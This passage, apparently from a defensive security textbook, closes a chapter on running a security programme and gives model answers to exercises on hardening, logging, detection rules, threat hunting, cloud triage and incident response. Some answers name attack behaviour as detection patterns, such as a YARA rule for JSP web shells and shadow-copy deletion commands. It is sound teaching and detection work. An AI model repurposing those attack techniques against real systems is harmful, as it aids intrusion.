Assign a facilitator who does not play and a note-taker. Afterwards, produce actions with owners and dates, exactly as for a real incident's lessons-learned review (Chapter 13).

### 16.7 People

Technology is only as good as the people using it, and security teams are often small and stretched.

**Roles** you will meet in defensive teams: SOC analyst, incident responder, detection engineer, threat hunter, threat intelligence analyst, digital forensic analyst, security engineer (who builds and runs the tools), cloud security engineer, vulnerability management analyst, and security architect. Small teams combine several of these in each person.

**Avoiding burnout.** Alert fatigue, night shifts and the stress of incidents wear people down. Protect your team by tuning noisy detections (Section 16.4), automating repetitive work, rotating on-call fairly with real time off afterwards, running blameless reviews, and recognising the invisible work of preventing incidents.

**Security awareness** for the whole organisation works best when it is short, frequent and practical, and when reporting is easy and rewarded. Measure how many people report a suspicious email, and how quickly, not just how many click; one fast report can let the SOC remove a phishing campaign from every inbox before most people see it.

**Careers.** Entry routes into defensive security include help desk and system administration roles, SOC analyst positions and internships. Practical evidence of skill matters most: a lab notebook (Chapter 15), write-ups of hosted investigations, detection rules you have written and tested, and contributions to open-source security projects. Certifications can help you get past hiring filters; common defensive ones include CompTIA Security+ and CySA+, Blue Team Level 1 (BTL1), Microsoft's SC-200, and the GIAC certifications GCIH (incident handling), GCIA (intrusion analysis) and GCFA (forensics). Choose them for what you want to learn, and check current content and prices yourself, since both change.

### 16.8 Budget and the business case

Leaders fund what they understand. Speak in terms of risk to the business, not technology:

- **Tie requests to specific risks.** "Our backups can be deleted by anyone with domain administrator rights; a ransomware attack could stop operations for weeks. Immutable backup storage costs X per year and removes that risk" is far stronger than "we need a better backup product".
- **Show options.** Present doing nothing, a minimum option and a recommended option, each with cost and the risk it leaves.
- **Use your own data.** Incident metrics, coverage gaps, test findings and near misses make risks concrete.
- **Count people and time.** Tools need people to run them; a SIEM nobody tunes or watches is an expensive log archive.

A one-page quarterly report works well: top risks and their trend, the metrics from Section 16.5, incidents and what they taught, progress on last quarter's actions, and decisions or funding needed.

### 16.9 A first-year plan for a small organisation

If you are starting from little, this sequence follows the risk logic above. Adjust it to what you find.

| When | Focus |
| --- | --- |
| Days 1 to 30 | Asset and account inventory; MFA for email, remote access and administrators; check that backups exist, are offline or immutable, and restore; identify internet-facing systems and patch the worst |
| Days 31 to 90 | EDR on all endpoints; central logging of identity, email, endpoint and firewall events; an incident response plan with contacts and a severity scale; first tabletop |
| Months 4 to 6 | Hardening baselines for Windows and Linux (Chapters 2 and 3); vulnerability scanning with service level targets; decide between in-house monitoring and MDR |
| Months 7 to 9 | Detection engineering for priority techniques with tests; runbooks; secure development basics for in-house software (Chapter 10); cloud configuration checks (Chapter 11) |
| Months 10 to 12 | Purple-team exercise; restore test of a critical system; review metrics and risks; plan year two |

### 16.10 Closing thoughts

Defence is never finished, and that is not failure. Attackers need one gap; defenders need layers, visibility, practised response and the habit of learning from every incident, test and near miss. If you take one idea from this book, take the loop that runs through every chapter: decide what matters, make it harder to attack, make sure you would see an attack, practise responding, and measure honestly whether it is working. Then do it again, a little better each time.

### Key points

- Borrow structure: CIS Controls IG1 as a first checklist, NIST CSF 2.0 functions for reporting, ISO 27001 when certification is needed.
- Start from the organisation's most important assets and likely attacks, not from tools.
- Outsourcing monitoring to an MDR provider can work well, but accountability and business context stay inside.
- Manage detections as a portfolio: measure coverage of priority techniques per platform, and alert quality per rule.
- Choose metrics that track risk, report trends with owners and targets, and beware metrics that are easy to game.
- Test yourself with tabletops, purple teams, penetration tests and, when mature, red teams, always with written authorisation.
- Protect your people from burnout, and make the business case in the language of business risk.

### Exercises

1. **(E)** Map each of these activities to a NIST CSF 2.0 function: restoring a server from backup, tuning a SIEM rule, keeping an asset inventory, approving the security policy, enforcing MFA.
2. **(E)** Why is "number of attacks blocked by the firewall" a poor metric for leadership? Suggest a better one for the same concern.
3. **(M)** Add a `platform` column to `priority_techniques.csv` (allowing one technique to appear once per platform) and to the detection inventory, and change `coverage.py` to count coverage per platform. Does T1027 still show as covered on Linux?
4. **(M)** Extend `alert_quality.py` to report the median time to triage per rule and to flag rules whose true positives took longer than four hours to be picked up. Why might a rule with good precision still be a problem?
5. **(M)** Write a tabletop scenario with five injects for a business email compromise in which a supplier's bank details were changed and a payment has already been sent.
6. **(H)** Write a one-page business case asking for immutable backup storage for a 200-person company, using the structure in Section 16.8. Include doing-nothing, minimum and recommended options, and state which risks each option leaves.


## Appendix A. Solutions to the Exercises

Model answers follow. For design and writing exercises there are many good answers; ours show the points a strong answer covers. Code answers marked *tested* were run on the book's test machine with the outputs shown; anything else is marked as not run.

### Chapter 1

1. Asset: the customer database and the payroll system. Vulnerability: the expired TLS certificate and the shared admin password. Threat: the ransomware group.
2. MFA: preventive. Nightly backup: corrective (it makes recovery possible; some frameworks call it a recovery control). Alert on 20 failed logins: detective. Disk encryption: preventive. Restoring a deleted file: corrective.
3. A good answer lists five concrete risks in the form "threat exploits vulnerability to harm asset", scores likelihood and impact on the same 1 to 5 scale as Section 1.2, and picks first actions that reduce the top risks cheaply, usually MFA, patching an exposed system or testing backups. Watch for risks that are really controls ("no firewall") rather than harms.
4. T1566 Phishing has the sub-techniques Spearphishing Attachment (T1566.001), Spearphishing Link (.002), Spearphishing via Service (.003) and Spearphishing Voice (.004). Mitigations include user training, antivirus and email filtering, restricting web-based content and software configuration such as email authentication. Useful data sources include application logs from the mail gateway, network traffic content and file creation on endpoints. Check the site itself, since ATT&CK is updated twice a year.
5. IP addresses sit at the bottom of the Pyramid of Pain: the group can change them in minutes. Keep the block list as a cheap extra, but add detections of the group's behaviour, which is costly for them to change: for example the tools they use to disable backups and security software, mass file renames, `vssadmin` or `wmic shadowcopy delete` commands, unusual remote service creation, and data staging before exfiltration. Add hardening that removes their usual path: MFA on remote access, patched VPN devices and offline backups.
6. A strong current profile is honest and evidence-based, for example: Govern *partial* (a policy exists but no one owns risk decisions); Identify *partial* (a server list but no laptop or SaaS inventory); Protect *partial* (MFA on email only); Detect *not started* (logs stay on each machine); Respond *not started* (no plan or contacts); Recover *partial* (nightly backups never tested). The target profile a year later raises each function by one step with named evidence: an asset inventory, MFA everywhere, central logging with a few alerts, a tested incident plan and a quarterly restore test.

### Chapter 2

1. `PasswordAuthentication no` (with `KbdInteractiveAuthentication no`) stops password guessing entirely. Before reloading, confirm that you can log in with a key in a *second* session, that `sshd -t` passes, and that console access exists in case you lock yourself out.
2. *Tested:* `awk -F: '$3 == 0 {print $1}' /etc/passwd` printed only `root` on the test machine. UID 0 means full root rights whatever the account's name, so a second UID 0 account is a classic backdoor that survives a root password change.
3. *Tested:* in the ruleset from Section 2.5, define `APP_NET = 10.0.20.0/24` next to `ADMIN_NET` and replace the public web line with:

   ```text
   # PostgreSQL from the application subnet only
   tcp dport 5432 ip saddr $APP_NET accept
   ```

   `nft -c -f db_nftables.conf` reported no errors. Remember that PostgreSQL's own `pg_hba.conf` should also limit which hosts and users may connect; the firewall is one layer.
4. `-w /etc/hosts -p wa -k hosts_change` in a file under `/etc/audit/rules.d/`, loaded with `augenrules --load`; search with `ausearch -k hosts_change -i`. (On the test machine the rules were already locked with `-e 2`, so new rules only take effect after a reboot, a useful reminder of what immutable mode means.)
5. Add a check that reads each file and fails on the text, for example:

   ```python
   def check_sudoers_nopasswd():
       bad = []
       for path in glob.glob("/etc/sudoers.d/*"):
           with open(path) as f:
               if any("NOPASSWD" in line and not line.lstrip().startswith("#") for line in f):
                   bad.append(path)
       return ("FAIL", f"NOPASSWD in {', '.join(bad)}") if bad else ("PASS", "no NOPASSWD rules")
   ```

   It must run as root, because files in `/etc/sudoers.d/` are normally readable only by root. Ignoring comment lines avoids false failures from commented-out examples.
6. The report should show the before and after Lynis hardening index, list each change with the section it came from, and justify every item deliberately skipped (for example "kept IPv6 because the hosting provider requires it"). The reasoning about what *not* to apply is the mark of a good answer.

### Chapter 3

1. One stolen hash or password then unlocks every laptop, so an attacker moves laterally with no further effort (pass-the-hash works with the hash alone). Windows LAPS gives each machine a unique, rotated local Administrator password stored in Active Directory or Entra ID.
2. Weakest to strongest: SMS code, authenticator app code, push approval with number matching, FIDO2 security key. Only FIDO2 (and other phishing-resistant methods such as Windows Hello for Business and certificate-based authentication) resist an adversary-in-the-middle phishing site, because the key checks the site's origin.
3. Logging on to a tier 2 device with a tier 0 account leaves tier 0 credentials on a machine exposed to email and browsing; anyone who compromises the laptop can steal them and own the domain. Give the admin a separate, unprivileged account for printer work (or have the help desk do it), keep the Domain Admin account for domain controllers via a privileged access workstation, and enforce the separation with logon restrictions (Authentication Policy Silos or "Deny log on" user rights).
4. *Tested:* add, before the other checks,

   ```python
   if not row["PasswordLastSet"]:
       findings.append(("HIGH", "enabled account whose password was never set"))
   ```

   With the sample row `"svc.scan2","True","","","False","0","False","",""` the review printed `HIGH   svc.scan2      enabled account whose password was never set` as well as the stale-account finding.
5. Deploy the rule in audit mode to all 2,000 machines through Intune or Group Policy; collect a few weeks of audit events (Microsoft Defender event 1122 or the Defender portal's ASR report); identify legitimate applications triggered by the rule and create the narrowest exclusions; switch to block mode for a pilot group of IT and willing users; then roll out in waves with a help desk briefing and a quick way to report problems. Keep monitoring block events afterwards.
6. A strong set includes: require MFA for all users (excluding two monitored break-glass accounts); require phishing-resistant MFA for admin roles; block legacy authentication; require compliant or hybrid-joined devices for access to sensitive apps; require MFA and a password change on high user risk and block on high sign-in risk (with Entra ID P2); block or restrict sign-ins from countries where you do not operate; and limit session lifetime for unmanaged devices. For each, name the attack it stops: password spraying, phishing, token replay, legacy protocol abuse and so on. Pilot every policy in report-only mode first.

### Chapter 4

1. In a flat network, ransomware can (a) spread from workstation to workstation over SMB and RDP, addressed by blocking workstation-to-workstation traffic; (b) reach and encrypt backup servers, addressed by an isolated backup network and immutable backups; and (c) reach domain controllers and management interfaces from any machine, addressed by a management zone reachable only from jump hosts.
2. `p=none` asks receivers to take no action on failing mail and only send reports. It is the monitoring stage: use the reports to find all legitimate senders, then move to `p=quarantine` and finally `p=reject`, which actually stops spoofing.
3. *Tested:* add `define IF_GUEST = "vlan50"` and, before the egress blocking rules:

   ```text
   # Guest Wi-Fi: web to the internet only (DNS is served to guests by the router itself)
   iifname $IF_GUEST oifname $IF_WAN tcp dport { 80, 443 } accept
   iifname $IF_GUEST oifname $IF_WAN udp dport 443 accept
   ```

   No rule lets the guest VLAN reach an internal interface, so the default drop policy keeps it out. `nft -c` reported no errors. Guests also need DNS: serve it from the router (an input-chain rule) or allow UDP and TCP 53 to a public resolver.
4. Plain English: the server may connect only to the payment provider's API on TCP 443 and to the internal update server; DNS only to the internal resolver; everything else is denied and logged. As rules, ideally through a proxy that allows the provider's hostname (providers' IP addresses change, so a hostname allowlist on a proxy is more robust than IP rules); otherwise allow TCP 443 to the provider's published address ranges, TCP 443 or 8530 to the internal update server, UDP and TCP 53 to the resolver, and drop the rest with logging. Review the provider's published ranges regularly.
5. Not run (it depends on live DNS): use `dns.resolver.resolve(domain, "TXT")` and `dns.resolver.resolve("_dmarc." + domain, "TXT")`, join each record's strings, and count records starting with `v=spf1`. RFC 7208 requires a single SPF record; with two, receivers return a "permerror" and SPF fails for all mail, which also undermines DMARC alignment based on SPF. Catch `NXDOMAIN` and `NoAnswer` and report them as missing records.
6. A good design names each zone, its members, and every allowed flow with a business reason; everything else is denied. The three changes that most reduce a compromised laptop's blast radius are usually: block workstation-to-workstation traffic, put admin interfaces and domain controllers behind a management zone, and isolate backups.

### Chapter 5

1. Event 4688 (or Sysmon event 1). To include the command line, enable the Group Policy setting "Include command line in process creation events" in addition to auditing process creation.
2. Logon type 10 (RemoteInteractive). Ordinary users have no reason to use RDP to a domain controller, so it means an administrator, or an attacker with administrator credentials, working interactively on the most sensitive server.
3. Add two patterns to the parser, for example:

   ```python
   INVALID = re.compile(r"Invalid user (?P<user>\S*) from (?P<ip>[\d.:a-f]+) port (?P<port>\d+)")
   PREAUTH = re.compile(r"Disconnected from authenticating user (?P<user>\S+) (?P<ip>[\d.:a-f]+) "
                        r"port (?P<port>\d+) \[preauth\]")
   ```

   mapped to `event.action` values such as `ssh_invalid_user` (outcome failure) and `ssh_disconnect_preauth` (outcome unknown). Test with one line of each kind and a line that should match neither. Note that the invalid user name can be empty, hence `\S*`.
4. Using 1 GB = 1,000 MB: workstations 2,000 × 40 MB = 80 GB, servers 20 × 500 MB = 10 GB, domain controllers 2 × 3 GB = 6 GB, so 96 GB a day. Ninety days hot needs about 8.6 TB (more with replicas). A year in cold storage is 96 × 365 = 35 TB raw, about 3.5 TB at 10 to 1 compression.
5. *Tested* on Chapter 5's `events.jsonl`:

   ```text
   $ jq -rs 'map(select(.event.outcome=="failure")) | group_by(.source.ip)
       | map({ip: .[0].source.ip, failures: length, users: (map(.user.name) | unique | length)})
       | sort_by(-.users)[] | "\(.ip)\t\(.failures) failures\t\(.users) users"' events.jsonl
   198.51.100.23	40 failures	6 users
   203.0.113.77	12 failures	1 users
   ```

   Spraying shows many distinct users with few attempts each; brute force shows many failures against one or very few users. `198.51.100.23` is guessing common account names; `203.0.113.77` is hammering one account.
6. The plan should cover Microsoft 365 unified audit and Entra ID sign-in logs (initial access, persistence, collection), Defender or EDR telemetry and Windows Security plus Sysmon events from laptops (execution, persistence, credential access, lateral movement), Linux auditd, auth and application logs plus AWS CloudTrail, VPC Flow Logs and GuardDuty (all tactics in the cloud), and VPN logs (initial access). For each, state the transport (agent, API connector, syslog over TLS), retention (for example 90 days hot and one year cold), and an owner.

### Chapter 6

1. A map's fields must all match (AND). A list of maps or values matches if any item matches (OR).
2. Attackers copy and rename `powershell.exe` to evade rules on the file name. `OriginalFileName` comes from the executable's version information, which renaming does not change.
3. Time-of-day logic usually lives in the SIEM: in the converted query, in a correlation or scheduled search, or as an enrichment field (such as `business_hours: false`) added at ingest that rules can test. *Tested* rule and tests:

   ```yaml
   title: User Account Created Outside the Provisioning Service
   id: 7c1e5a90-3b2d-4f68-9e04-1d6a8b2c5f43
   status: test
   tags:
     - attack.persistence
     - attack.t1136.002
   logsource:
     product: windows
     service: security
   detection:
     selection:
       EventID: 4720
     filter_idm:
       SubjectUserName: 'svc_idm'
     condition: selection and not filter_idm
   level: medium
   ```

   ```text
   User Account Created Outside the Provisioning Service
     ok   admin creates a user by hand (fired=True)
     ok   unknown account creates a user (fired=True)
     ok   provisioning service creates a user (normal) (fired=False)
     ok   a different event from the same admin (fired=False)

   all tests passed
   ```

4. *Tested:* a rule with `selection: EventID: 1102` and `condition: selection` converts to `EventID=1102` for Splunk and `EventID:1102` for Lucene (with `--without-pipeline`; a real deployment adds the Windows pipeline so the log source is included). Give it high severity: clearing the security log is rare in normal operations and is a common step in covering tracks, so every occurrence deserves prompt review.
5. *Tested:* the core of `spray_detect.py` keeps each source's recent failures in a time window and alerts when they cover enough distinct users:

   ```python
   q = recent[ip]
   q.append((ts, user))
   while (ts - q[0][0]).total_seconds() > args.window:
       q.popleft()
   users = {u for _, u in q}
   if len(users) >= args.users and ip not in alerted:
       alerted.add(ip)
       print(f"ALERT {ts.isoformat()} password spraying: {ip} failed against "
             f"{len(users)} different users in {args.window}s ({len(q)} failures)")
   ```

   With twelve failures from `192.0.2.150` against different accounts added at 15-second intervals, it printed `ALERT 2026-12-22T11:32:15+00:00 password spraying: 192.0.2.150 failed against 10 different users in 600s (10 failures)`, and nothing for the original events, where the busiest source tried only six users.
6. A good answer is a table with technique, rule source (SigmaHQ path or your own), required log source and configuration (for example "Sysmon event 10 with LSASS access logging"), test status, and any gaps.

### Chapter 7

1. A TAP is a hardware device that copies every frame, in both directions, passively; it does not drop traffic under load. A SPAN port is a switch feature that copies traffic to another port; it is cheap but can drop packets when busy (the switch treats copies as low priority, and both directions of a full-duplex link may exceed the SPAN port's speed). For a busy sensor, drops mean missed detections, so prefer a TAP or a packet broker.
2. `dns.query` is a sticky buffer: the content and `pcre` matches after it apply only to the DNS query name, not to the whole packet, which makes the rule accurate and fast.
3. *Tested:*

   ```text
   alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"BOOK HTA or VBScript file requested over HTTP"; flow:established,to_server; http.uri; pcre:"/\.(hta|vbs)(\?|$)/i"; classtype:trojan-activity; sid:9000005; rev:1;)
   ```

   A capture built with the Appendix D helpers contained requests for `/docs/invoice.HTA`, `/update.vbs?id=7` and `/docs/hta-guide.html`. Suricata raised sid 9000005 twice, for the first two only. The `(\?|$)` part lets a query string follow the extension, and `/i` catches upper case.
4. *Tested:* read the allowlist into a set of `ip:port` strings and skip matching flows before grouping. With `10.0.20.10:443` allowlisted, the monitoring agent's perfectly regular check-in disappeared from the output and the real beacon remained:

   ```text
   source        destination      port  conns  mean gap     cv  verdict
   10.0.10.25    198.51.100.66    8080     60     59.8s  0.026  BEACON?
   10.0.10.25    93.184.1.1         80     15    196.6s  0.727
   ```

   Record a reason and review date beside each allowlist entry, as the example file does.
5. The TXT-record signal: CDNs generate many long, random-looking hostnames (so they score on unique names, label length and entropy) but serve ordinary A and AAAA records. Allowlist exact registered domains (compare the parent domain exactly, never with a substring or "ends with" test, which `evil-cdnexample.net` would pass), keep allowlisted domains visible in a low-priority report, and still alert if an allowlisted domain starts showing TXT-heavy or very high-volume patterns.
6. *Tested:* `exfil_detect.py` sums `bytes_toserver` and `bytes_toclient` from EVE flow events for each internal-to-external pair and flags uploads over 100 MB with a ratio above 5. With test data for a host that sent 240 MB to one address and a video-call host that sent 150 MB but received 900 MB:

   ```text
   10.0.10.31    203.0.113.200       240.0 MB up      1.2 MB down  ratio  204.8  EXFIL?
   10.0.10.25    198.51.100.10       150.0 MB up    900.0 MB down  ratio    0.2
   ```

   A pitfall found while testing: Python's `ipaddress.is_private` also treats the documentation ranges (such as 203.0.113.0/24) as private, so the first version silently ignored every test flow. Define your own internal ranges explicitly instead.

### Chapter 8

1. For example: "An attacker has persisted on our Windows servers through a service whose binary lives outside `C:\Windows` and `C:\Program Files`, visible in System event 7045 in the last 30 days", and "A compromised account has been used to sign in from a hosting-provider network rather than our ISPs or VPN, visible in Entra ID sign-in logs".
2. Attackers' tools are rare in an environment; standard software runs everywhere. A program on 2 of 3,000 machines is either niche software that someone can explain quickly or something that should not be there; a program on 2,995 machines is almost certainly managed software.
3. *Tested:* add a stack of full image paths, normalising each user's folder so per-user installations stack together, and a masquerading check:

   ```python
   SYSTEM_BINARIES = {"svchost.exe", "lsass.exe", "csrss.exe", "services.exe"}
   SYSTEM32 = "c:\\windows\\system32\\"
   ...
   paths[re.sub(r"^c:\\users\\[^\\]+\\", r"c:\\users\\*\\", e["image"].lower())].add(e["host"])
   ...
   if basename(img) in SYSTEM_BINARIES and not img.startswith(SYSTEM32):
       print(f"  {e['host']}  {e['image']}  (parent {basename(e['parent'])})")
   ```

   ```text
   Rare full image paths (seen on <= 2 hosts):
     1 host(s)  c:\users\*\svchost.exe
     1 host(s)  c:\users\*\downloads\setuphelper.exe
     ...
   System binary names outside System32 (likely masquerading):
     WS017  C:\Users\Public\svchost.exe  (parent powershell.exe)
   ```

   Without the normalisation, the first run listed dozens of per-user Visual Studio Code installations as "rare", which shows why stacking needs thought about what to count. (A complete check would also allow `C:\Windows\SysWOW64` for 32-bit copies.)
4. Add, for example, `find /etc/sudoers.d -type f -newermt "-7 days" -ls` (or compare with a stored baseline of hashes) and `awk -F: '$3 == 0 && $1 != "root" {print "UID 0 account:", $1}' /etc/passwd`.
5. *Tested:*

   ```text
   rule JSP_Webshell_Request_To_Exec
   {
       meta:
           description = "JSP page that passes a request parameter to Runtime.exec"
       strings:
           $exec   = /Runtime\s*\.\s*getRuntime\s*\(\s*\)\s*\.\s*exec\s*\(/
           $param  = /request\s*\.\s*getParameter\s*\(/
           $jsp1   = "<%"
           $jsp2   = "%>"
       condition:
           filesize < 200KB and $jsp1 and $jsp2 and $exec and $param
   }
   ```

   It matched a three-line JSP shell that runs `request.getParameter("c")` and did not match a JSP report page that reads a parameter but never calls `exec`. Real shells obfuscate, so pair such rules with hunts for JSP files written by the application server's own process.
6. A strong answer quotes each technique's ATT&CK ID from the advisory, writes a testable hypothesis per technique, lists the exact log sources and fields needed, and is candid about gaps, which become logging improvements.

### Chapter 9

1. CVSS base scores describe how severe a vulnerability would be if exploited, from its technical characteristics. EPSS estimates the probability that it will be exploited in the wild in the next 30 days. Severity and likelihood are different questions.
2. The first step is "where do we run this?". With an accurate inventory (including software versions and internet exposure) that is a query; without one it is days of asking teams, while attackers scan the internet in hours.
3. *Tested:* EPSS 0.71 on an internet-facing host meets the rule `epss >= 0.5 and exposed`, so the prediction is P1 despite the moderate CVSS of 7.2. The run agreed: `P1  48 hours   mft-01  7.2  0.710 no  yes  File transfer server deserialisation flaw`, third in the list, and it entered the method's top three. File-transfer servers have been mass-exploited repeatedly, which is exactly the pattern EPSS captures.
4. Parse the column with `date.fromisoformat`, split findings into active and excepted lists, print excepted ones in their own section with the expiry date, and print a warning (and treat the finding as active) when the date is in the past. Expired exceptions are a common audit finding, so make them loud.
5. Example record: *Risk:* the imaging workstation runs an unsupported Windows version that will not receive security fixes; compromise could disrupt diagnosis or expose patient data. *Compensating controls:* place it on an isolated VLAN reachable only from the imaging archive; block internet access; disable unused services and removable media; apply application allowlisting; monitor its network traffic; restrict who can log on. *Owner:* head of radiology, with IT security as adviser. *Review date:* six months, or on any vendor update. Also record the manufacturer's support statement and a plan to replace the device.
6. Not run (it depends on downloading the current files): load CISA's KEV JSON (`vulnerabilities` list with `cveID`, `vendorProject` and `dateAdded`), load the EPSS CSV (columns `cve`, `epss`, `percentile`, after a comment line), join on CVE ID, sort by EPSS, and count vendors among entries added in the last 12 months. The usual result is that a small number of vendors of internet-facing products (VPNs, firewalls, file transfer and remote access tools) dominate, which argues for prioritising patching and exposure management of edge devices.

### Chapter 10

1. Changing a price in a request: Tampering. Denying an order: Repudiation. An error page showing a database password: Information disclosure.
2. The key is still in the repository's history, in every clone and fork, and possibly in caches and CI logs; anyone who copied it can still use it. Revoke and replace the key first, then clean the history if you wish.
3. *Tested* (the path check): resolve the requested path and require that its parent is exactly the reports folder:

   ```python
   REPORTS = Path("reports").resolve()

   def report_path(name):
       candidate = (REPORTS / name).resolve()
       if candidate.parent != REPORTS or not candidate.is_file():
           return None
       return candidate
   ```

   ```text
   'q4.txt'                         -> allowed: Q4 summary
   '../../etc/passwd'               -> refused
   '/etc/passwd'                    -> refused
   'q4.txt/../../safe_path.py'      -> refused
   'missing.txt'                    -> refused
   ```

   Bandit reported no issues. In the Flask route, return 404 when `report_path` returns `None`, and serve the file with `send_file`. Flask's `send_from_directory` performs a similar check for you.
4. `pip-audit -r requirements.txt -f cyclonedx-json -o sbom.json` (or `cyclonedx-py requirements requirements.txt`) produces the SBOM. Direct dependencies are the ones in your requirements file; everything else in the SBOM is transitive. With a lock file or `pipdeptree`, you can see which direct dependency pulled in each transitive one.
5. For example: pin every action to a full commit SHA, as the workflow's own comment says (tags can be moved); run Gitleaks with a configuration and allowlist so known test secrets do not break builds, and decide whether it should block merges; and add the dependency audit's results as an artifact or code-scanning upload so findings are visible rather than only failing the job. Also consider limiting `pull_request` runs from forks and caching scanner installs.
6. The answer should include the diagram with trust boundaries, at least eight threats spread across all six STRIDE categories, a likelihood and impact rating for each, and a concrete mitigation with an owner.

### Chapter 11

1. The cloud provider patches the operating system of a managed database service; you are responsible for database users, their permissions and the data.
2. A deactivated key keeps its identity and history, so investigators can still see its creation and last-used details and spot further attempts to use it in CloudTrail; it can also be reactivated if deactivation breaks a critical system unexpectedly. Delete it once the investigation no longer needs it.
3. *Tested:*

   ```python
   if name == "AssumeRole":
       role_account = (req.get("roleArn") or "::::").split(":")[4]
       caller_account = r["userIdentity"].get("accountId")
       if role_account and caller_account and role_account != caller_account:
           yield "MEDIUM", f"cross-account AssumeRole from {caller_account} into {role_account}"
   if name == "UpdateAssumeRolePolicy":
       doc = req.get("policyDocument", "")
       accounts = set(re.findall(r"arn:aws:iam::(\d{12}):", doc)) - {r.get("recipientAccountId")}
       if accounts:
           yield "HIGH", f"trust policy of {req.get('roleName')} now allows account(s) {', '.join(sorted(accounts))}"
   ```

   With three test records (a role assumed from account 999988887777, a trust policy changed to admit that account, and a normal same-account role assumption), it flagged the first two and not the third:

   ```text
   2026-12-22T10:00:00Z  MEDIUM   ?              203.0.113.9     cross-account AssumeRole from 999988887777 into 111122223333
   2026-12-22T10:05:00Z  HIGH     dev-alex       203.0.113.9     UpdateAssumeRolePolicy for ReportsReader
   2026-12-22T10:05:00Z  HIGH     dev-alex       203.0.113.9     trust policy of ReportsReader now allows account(s) 999988887777
   ```

   The `?` appears because a caller from another account is identified only by account, not by user name. We also changed the persistence message to name the role, which previously read "for self".
4. *Checked as valid JSON, not deployed:*

   ```json
   {
     "Version": "2012-10-17",
     "Statement": [
       {
         "Sid": "ProtectSecurityLogging",
         "Effect": "Deny",
         "Action": ["cloudtrail:StopLogging", "cloudtrail:DeleteTrail", "guardduty:DeleteDetector"],
         "Resource": "*",
         "Condition": {"ArnNotLike": {"aws:PrincipalArn": "arn:aws:iam::*:role/SecurityAdmin"}}
       }
     ]
   }
   ```

   Service Control Policies apply to every principal in the accounts below them, including account administrators, and cannot be changed from inside a member account. An attacker who gains administrator rights in one account therefore cannot switch off logging, whereas an IAM policy inside that account could simply be edited. (SCPs do not apply to the organisation's management account, which is one more reason to run no workloads there.)
5. Add an `aws_s3_bucket_logging` resource for the reports bucket pointing at a separate log bucket (which itself needs encryption, public access blocking and versioning), and inside the reports bucket resource add a comment such as `# checkov:skip=CKV_AWS_144:Replication not required; data is reproducible from source systems`. Re-running Checkov should show the logging check passing and the replication check reported as skipped with your reason, not failed. Not run for this answer; the exact check IDs depend on your Checkov version, so copy them from your own output.
6. The timeline should list each attacker step with its CloudTrail event name, time, source IP and identity, the triage script's findings, and the containment you would apply. Deleting everything afterwards, including the test user's keys, is part of the exercise.

### Chapter 12

1. An event is any observable occurrence (a failed login). An incident is an event or series of events that harms or threatens security and needs a response. A breach is an incident with confirmed unauthorised access to or disclosure of data, often a legal term that triggers notification duties. Calling something a breach in writing before the facts are known can create legal obligations and alarm, so use "incident" until counsel agrees otherwise.
2. The incident commander must keep the whole picture: priorities, decisions, communication and resources. Hands-on analysis absorbs attention, so coordination slips and decisions wait.
3. (a) SEV3, or SEV4 once confirmed: credentials were exposed but contained within minutes with no use; still check for sign-ins from other sessions and reset the password. (b) SEV1: ransomware on several servers suggests a wider intrusion and active damage. (c) SEV2 at least, escalating to SEV1 if stolen browser sessions or keys were used: infostealers take cookies and tokens, so revoke the developer's sessions and rotate any credentials on the laptop immediately.
4. Read each source into the timeline's common event structure (time in UTC, host, source, description): reuse the `auth.log` regular expressions from Chapter 5 and map process events from `process_events.jsonl` with their `@timestamp`, `host` and command line; then filter on host `WS017` and sort. Watch time zones: syslog lines often carry local time without a zone.
5. The checklist should include detection signs (new inbox rules, forwarding, sign-ins from unusual locations, complaints from suppliers), first actions (reset password, revoke sessions, check MFA methods), evidence (sign-in and mailbox audit logs, the rules themselves, message traces), containment (remove rules, forwarding and OAuth grants, block attacker IPs), people (finance, legal, the user's manager, the bank), and customer and supplier communication. Section 13.6 gives a model.
6. A good plan is short and usable under stress: purpose and scope, the severity table, roles with named backups, contact lists including external parties (insurer, legal, IR firm, law enforcement), the first-hour checklist, communication rules, evidence handling and a review schedule.

### Chapter 13

1. Powering off destroys memory, which may hold the only copy of the attacker's tools, keys and network connections, and the shutdown itself can trigger malware actions. Isolate instead, then collect memory.
2. If persistence remains, the attacker can capture the new passwords as soon as they are set, through a keylogger, a credential-dumping task or a modified authentication component, and the reset achieves nothing.
3. Add `ip daddr 10.0.20.53 meta l4proto { udp, tcp } th dport 53 accept` to the output chain, and `ip saddr 10.0.20.53 ct state established accept` to the input chain, because the original input chain accepts replies only from the responders and the EDR server. The risk: DNS can carry data, so malware on the quarantined host could tunnel commands or data through the resolver. Monitor the host's queries closely, or better, provide name resolution through static entries for the few names responders need.
4. Add an argument with `action="append"` for patterns and skip any relative path that matches one with `fnmatch.fnmatch(rel, pattern)` in both the manifest and the check. Test with a changed file under `cache/` (no longer reported) and a changed file elsewhere (still reported). Keep ignore patterns narrow: an attacker who learns that `cache/*` is ignored will hide a web shell there.
5. Grouping time to detect by `detected_by` usually shows automated detections (EDR, SIEM) with short times and external or manual discoveries (customers, hunts, auditors) with long ones. Each long external discovery points at a missing automated detection, which becomes an action.
6. The record should include decisions such as isolating sites, engaging the insurer and an IR firm, rebuilding identity infrastructure, whether to consider payment (and who decides), notification and communication, and the restoration order without the backup server, with the owner and information each decision needs. The scenario usually exposes the importance of offline or immutable backups.

### Chapter 14

1. System clock (needed to interpret everything else), network connections (change in seconds), memory image (lost at power-off), disk (persists but changes with use), then the firewall logs on the central server (safe from the host's power state, though subject to retention). Some responders capture memory before listing connections, because listing them changes memory slightly; either order is defensible if you record it.
2. An attacker with root access may have replaced them with versions that hide their processes and connections, and running the local binaries also changes the system's state. Run trusted, statically linked copies from your own media.
3. *Tested:* without `conv=noerror,sync`, `dd bs=4M` copied the final 2 MiB as a short block without padding, so the image was exactly 35,651,584 bytes and the hashes matched. Use `noerror,sync` (with a small block size such as 512 bytes) only for media with read errors, where you want `dd` to continue past bad sectors and keep later data at the right offsets; better still, use `ddrescue`.
4. Shell histories (`/root/.bash_history`, `/home/*/.bash_history` and other shells' files) and listings of `/tmp` and `/dev/shm` with `ls -la --time-style=full-iso`. `/dev/shm` is memory-backed and lost at reboot, so it belongs with the volatile collections; `/tmp` may also be memory-backed on some systems. Collect them early, before the disk image. Remember that a running shell writes its history only when it exits.
